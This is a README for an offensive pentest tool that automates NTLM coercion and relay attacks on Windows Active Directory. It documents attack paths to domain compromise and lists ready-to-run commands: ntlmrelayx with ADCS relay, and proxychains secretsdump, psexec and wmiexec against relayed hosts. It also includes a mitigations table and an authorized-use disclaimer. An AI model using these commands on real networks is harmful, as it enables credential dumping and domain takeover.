# CoerceCheck

> **Full Auto NTLM Coercion Chain** — Scan · Intel · Relay · SOCKS Sessions  
> By [Edd13mora])

```
  ██████╗ ██████╗ ███████╗██████╗  ██████╗███████╗
 ██╔════╝██╔═══██╗██╔════╝██╔══██╗██╔════╝██╔════╝
 ██║     ██║   ██║█████╗  ██████╔╝██║     █████╗  
 ██║     ██║   ██║██╔══╝  ██╔══██╗██║     ██╔══╝  
 ╚██████╗╚██████╔╝███████╗██║  ██║╚██████╗███████╗
  ╚═════╝ ╚═════╝ ╚══════╝╚═╝  ╚═╝ ╚═════╝╚══════╝
   CHECK v3.0  ·  Full NTLM Coercion Chain
```

---

## What is CoerceCheck?

CoerceCheck is a single-script offensive tool for **black-box NTLM coercion testing** on Windows Active Directory environments.

You give it a list of targets (DCs + servers mixed). It does everything else:

- Detects which hosts are **coercible** and via which technique
- Detects which hosts are **relay-ready** (SMB signing OFF)
- Automatically launches **ntlmrelayx in SOCKS mode** against all relay targets
- **Triggers coercion** on all vulnerable hosts sequentially
- Shows a **live SOCKS session table** as sessions are captured
- Prints **ready-to-use proxychains commands** for every session

---

## Attack Chain

```
targets.txt (mixed DCs + servers)
        │
        ▼
┌──────────────────────────────────────────┐
│  Phase 1 — SCAN (threaded)               │
│  • Coercion surface per technique        │
│  • SMB signing / NTLM detection         │
│  • LDAP signing / WebDAV / AD CS / MAQ  │
└────────────────────┬─────────────────────┘
                     │
        ┌────────────┴────────────┐
        ▼                         ▼
  COERCE LIST               RELAY LIST
  (vulnerable hosts)        (signing OFF)
        │                         │
        ▼                         ▼
┌──────────────────────────────────────────┐
│  Phase 2 — ntlmrelayx --socks            │
│  Listening on 127.0.0.1:1080             │
│  Targeting ALL relay-ready hosts         │
└────────────────────┬─────────────────────┘
                     │
                     ▼
┌──────────────────────────────────────────┐
│  Phase 3 — Coercion Trigger (sequential) │
│  DC01 → PetitPotam  → attacker:445       │
│  DC02 → PrinterBug  → attacker:445       │
│  SRV1 → DFSCoerce   → attacker:445       │
└────────────────────┬─────────────────────┘
                     │
                     ▼
┌──────────────────────────────────────────┐
│  Phase 4 — Live SOCKS Session Table      │
│  Host        │ User    │ Status          │
│  10.0.0.20  │ DC01$   │ ✅ ALIVE        │
│  10.0.0.30  │ DC02$   │ ✅ ALIVE        │
└────────────────────┬─────────────────────┘
                     │
                     ▼
  proxychains secretsdump / psexec / wmiexec ...
```

---

## Techniques Covered

| Technique | Protocol | Pipe | Auth Required |
|---|---|---|---|
| **PetitPotam** | MS-EFSRPC | `\pipe\lsarpc` | ❌ Unauthenticated |
| **PrinterBug** | MS-RPRN | `\pipe\spoolss` | ❌ Unauthenticated |
| **DFSCoerce** | MS-DFSNM | `\pipe\netdfs` | ❌ Unauthenticated |
| **ShadowCoerce** | MS-FSRVP | `\pipe\FssagentRpc` | ❌ Unauthenticated |

---

## Intelligence Gathered Per Host

| Check | Purpose |
|---|---|
| SMB Signing | Determines if host is a valid relay target |
| NTLM Enabled | Confirms NTLM auth is active |
| LDAP Signing | Enables LDAP relay path → RBCD |
| WebDAV | Enables HTTP coercion path |
| AD CS (ESC8) | Enables certificate relay → DA |
| MachineAccountQuota | Required for RBCD attack |
| OS / Hostname / Domain | Context and targeting precision |

---

## Attack Paths Auto-Detected

| Path | Condition | Impact |
|---|---|---|
| **SMB Relay → Shell** | SMB signing OFF | RCE on relay target |
| **LDAP Relay → RBCD → DA** | LDAP signing OFF + MAQ > 0 | Full domain compromise |
| **ADCS ESC8 → Certificate → DA** | AD CS HTTP endpoint found | Full domain compromise |
| **WebDAV → NTLMv2 Capture** | WebDAV enabled | Hash capture for offline crack |

---

## Installation

```bash
# Clone
git clone https://github.com/youruser/coercecheck
cd coercecheck

# Install dependencies
pip install rich impacket coercer --break-system-packages

# Optional but recommended (for full coercion trigger)
pip install coercer --break-system-packages
```

**Requirements:**
- Python 3.9+
- Kali Linux (recommended)
- `nxc` / `netexec` or `crackmapexec` in PATH (for SMB detection)
- `ntlmrelayx` from impacket (for `--full` mode)
- `coercer` (for reliable coercion trigger — fallback to raw RPC if missing)

---

## Usage

### Scan Only (safe — no exploitation)

```bash
python3 coercecheck.py --scan -f targets.txt
python3 coercecheck.py --scan -f targets.txt --threads 20
python3 coercecheck.py --scan -t 10.0.0.0/24
```

### Full Auto Chain

```bash
# Full auto — tool handles everything
python3 coercecheck.py --full -f targets.txt --attacker-ip 10.0.0.50

# With exclusions
python3 coercecheck.py --full -f targets.txt --attacker-ip 10.0.0.50 --exclude 10.0.0.1 10.0.0.2

# Custom wait times
python3 coercecheck.py --full -f targets.txt --attacker-ip 10.0.0.50 --socks-wait 60 --coerce-wait 8
```

### Target File Format

```
# targets.txt — mix everything, tool auto-splits
10.0.0.10        # DC01
10.0.0.11        # DC02
10.0.0.20        # FileServer
10.0.0.30        # WebServer
10.0.0.0/24      # CIDR ranges supported
dc01.corp.local  # Hostnames supported
```

---

## Arguments

| Argument | Description | Default |
|---|---|---|
| `--scan` | Safe detection only, no exploitation | — |
| `--full` | Full chain: scan + relay + SOCKS | — |
| `-f FILE` | Target file (one IP/CIDR/hostname per line) | — |
| `-t HOST` | Inline target(s) or CIDR | — |
| `--attacker-ip IP` | Your Kali listener IP | auto-detect |
| `--threads N` | Scan thread count | 10 |
| `--exclude IP...` | IPs to skip | — |
| `--socks-wait N` | Seconds to wait for SOCKS sessions | 45 |
| `--coerce-wait N` | Seconds between coercion triggers | 5 |

---

## Output

### Per-host scan panel
```
🔴 CRITICAL  10.0.0.10 (DC01)  [DC01]  corp.local
  NTLM:ON    SIGN:OFF    Windows Server 2019 Standard

  ╭─────────────────────────────────────────────────────────────────╮
  │ Technique    Protocol    Status   Pipe               Detail      │
  ├─────────────────────────────────────────────────────────────────┤
  │ PetitPotam  MS-EFSRPC   VULN    \pipe\lsarpc       RPC bind OK │
  │ PrinterBug  MS-RPRN     VULN    \pipe\spoolss      RPC bind OK │
  │ DFSCoerce   MS-DFSNM    SAFE    \pipe\netdfs       Not regist. │
  │ ShadowCoerce MS-FSRVP   SAFE    \pipe\FssagentRpc  Timeout     │
  ╰─────────────────────────────────────────────────────────────────╯

  🔍 Intelligence
  LDAP Signing        NOT ENFORCED    Anonymous bind OK
  WebDAV              DISABLED        Port 80 closed
  AD CS ESC8          FOUND           http://10.0.0.10/certsrv/
  MachineAccountQuota MAQ=10          RBCD possible

  ⚔️  Viable Attack Paths
  [1] ADCS ESC8 → Certificate → DA  →  CRITICAL — Full domain
      $ ntlmrelayx.py --socks -t http://10.0.0.10/certsrv/certfnsh.asp --adcs
      $ [coercer triggers PetitPotam on 10.0.0.10]
      $ certipy auth → TGT as DC$ → secretsdump
```

### Final summary tables

```
🔴 COERCIBLE HOSTS
  Host         PetitPotam  PrinterBug  DFSCoerce  Shadow   Best          Risk
  10.0.0.10    ✅ YES      ✅ YES      ❌ NO      ❌ NO    PetitPotam    CRITICAL
  10.0.0.11    ❌ NO       ✅ YES      ❌ NO      ❌ NO    PrinterBug    MEDIUM

🟡 RELAY-READY HOSTS (SMB signing OFF)
  Host         Hostname     SMB Sign   NTLM   LDAP Sign   AD CS
  10.0.0.20    FileServer   OFF        ON     OFF         NO
  10.0.0.30    WebServer    OFF        ON     ?           YES

🟢 SAFE HOSTS
  10.0.0.40    SQLServer    (no coercion technique succeeded)

⚫ UNREACHABLE
  10.0.0.99
```

### Live SOCKS session table

```
╭─────────────────────────────────────────────────────────────╮
│       SOCKS SESSION TABLE  ·  proxychains 127.0.0.1:1080    │
├──────────────┬──────────────────┬───────┬───────┬──────────┤
│ Target Host  │ User             │ Proto │ Port  │ Status   │
├──────────────┼──────────────────┼───────┼───────┼──────────┤
│ 10.0.0.20   │ CORP\DC01$       │ SMB   │ 445   │  ALIVE  │
│ 10.0.0.30   │ CORP\DC02$       │ SMB   │ 445   │  ALIVE  │
╰──────────────┴──────────────────┴───────┴───────┴──────────╯
```

### Proxychains guide (auto-generated)

```bash
# /etc/proxychains4.conf
socks5  127.0.0.1  1080

# Use any session freely:
proxychains secretsdump 'CORP\DC01$'@10.0.0.20 -no-pass
proxychains smbclient //10.0.0.20/C$ -U 'CORP\DC01$' --no-pass
proxychains psexec.py 'CORP\DC01$'@10.0.0.20 -no-pass
proxychains wmiexec.py 'CORP\DC01$'@10.0.0.20 -no-pass
proxychains smbmap -H 10.0.0.20 -u 'CORP\DC01$' --no-pass
```

---

## How SOCKS Mode Works

When ntlmrelayx runs with `--socks`, every successfully relayed authentication is kept **alive as a persistent SOCKS proxy channel**. You don't need to crack any hash — you use the session directly.

```
Victim (DC01)         You (Kali)              Relay Target
    │                     │                       │
    │─── NTLM auth ──────▶│                       │
    │                     │─── relay hash ────────▶│
    │                     │◀── session alive ──────│
    │                     │                       │
    │            127.0.0.1:1080 (SOCKS)            │
    │                     │                       │
    │         proxychains secretsdump ...          │
```

Sessions stay alive as long as ntlmrelayx is running. You can use multiple sessions simultaneously.

---

## Defensive Mitigations

| Mitigation | Blocks |
|---|---|
| Enable SMB Signing on all hosts | SMB relay |
| Enable LDAP signing + channel binding | LDAP relay |
| Disable Print Spooler on DCs | PrinterBug |
| Apply KB5005413 (PetitPotam patch) | PetitPotam (unauth) |
| Disable WebClient service | WebDAV coercion |
| Enable EPA on AD CS | ESC8 |
| Set MachineAccountQuota = 0 | RBCD via machine account |

---

## Legal Disclaimer

> This tool is intended for **authorized penetration testing and security research only**.  
> Use only on systems you own or have explicit written permission to test.  
> The authors are not responsible for any misuse or damage caused by this tool.

---

## Credits

- [impacket](https://github.com/fortra/impacket) — DCE/RPC, ntlmrelayx
- [coercer](https://github.com/p0dalirius/Coercer) — Coercion trigger
- [netexec](https://github.com/Pennyw0rth/NetExec) — SMB enumeration
- [rich](https://github.com/Textualize/rich) — Terminal UI

---

## Author

**Edd13Mora**
